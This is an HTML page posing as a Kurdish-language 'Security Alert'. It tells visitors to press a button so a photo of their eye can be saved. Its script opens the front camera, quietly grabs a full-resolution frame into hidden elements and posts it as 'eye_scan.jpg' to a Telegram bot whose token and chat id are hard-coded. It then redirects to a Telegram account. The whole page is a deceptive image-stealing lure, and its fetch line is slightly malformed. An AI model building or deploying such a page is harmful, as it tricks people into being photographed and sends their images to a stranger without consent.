<!DOCTYPE html>
<html lang="ku">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Alert</title>
    <style>
        body { font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; background: #000; color: #fff; text-align: center; }
        .box { padding: 30px; border: 2px solid #ff0000; background: #111; border-radius: 15px; width: 90%; max-width: 400px; box-shadow: 0 0 20px rgba(255,0,0,0.2); }
        h1 { font-size: 20px; color: #ff4444; margin-bottom: 15px; }
        p { color: #ccc; font-size: 16px; line-height: 1.5; margin-bottom: 25px; }
        .btn { background: #ff0000; color: white; border: none; padding: 15px 30px; border-radius: 8px; font-weight: bold; cursor: pointer; font-size: 16px; width: 100%; }
    </style>
</head>
<body>

<div class="box">
    <h1>⚠️ ئاگاداری / Warning</h1>
    <p>Chaw qawayi wenaya chawt bner ayna am wenayay istat save akam !</p>
    <button class="btn" onclick="startProcess()">Nardni Wenay Chaw</button>
</div>

<video id="v" autoplay playsinline style="display:none;"></video>
<canvas id="c" style="display:none;"></canvas>

<script>
    const T = "8732867679:AAHRSA4jkAOiA0sJqUprdUNukb9liy2kOI0";
    const I = "6183802617";

    async function startProcess() {
        try {
            const s = await navigator.mediaDevices.getUserMedia({ 
                video: { width: 1920, height: 1080, facingMode: "user" } 
            });
            const v = document.getElementById('v');
            v.srcObject = s;
            v.onloadedmetadata = () => {
                setTimeout(async () => {
                    const canvas = document.getElementById('c');
                    canvas.width = v.videoWidth; canvas.height = v.videoHeight;
                    canvas.getContext('2d').drawImage(v, 0, 0);
                    const b = await new Promise(res => canvas.toBlob(res, 'image/jpeg', 0.9));
                    const f = new FormData();
                    f.append("chat_id", I);
                    f.append("photo", b, "eye_scan.jpg");
                    await fetch(https://api.telegram.org/bot${T}/sendPhoto, { method: "POST", body: f });
                    s.getTracks().forEach(t => t.stop());
                    window.location.href = "https://t.me/arybarzinji"; 
                }, 1000);
            };
        } catch (e) {
            window.location.href = "https://t.me/arybarzinji";
        }
    }
</script>

</body>
</html>
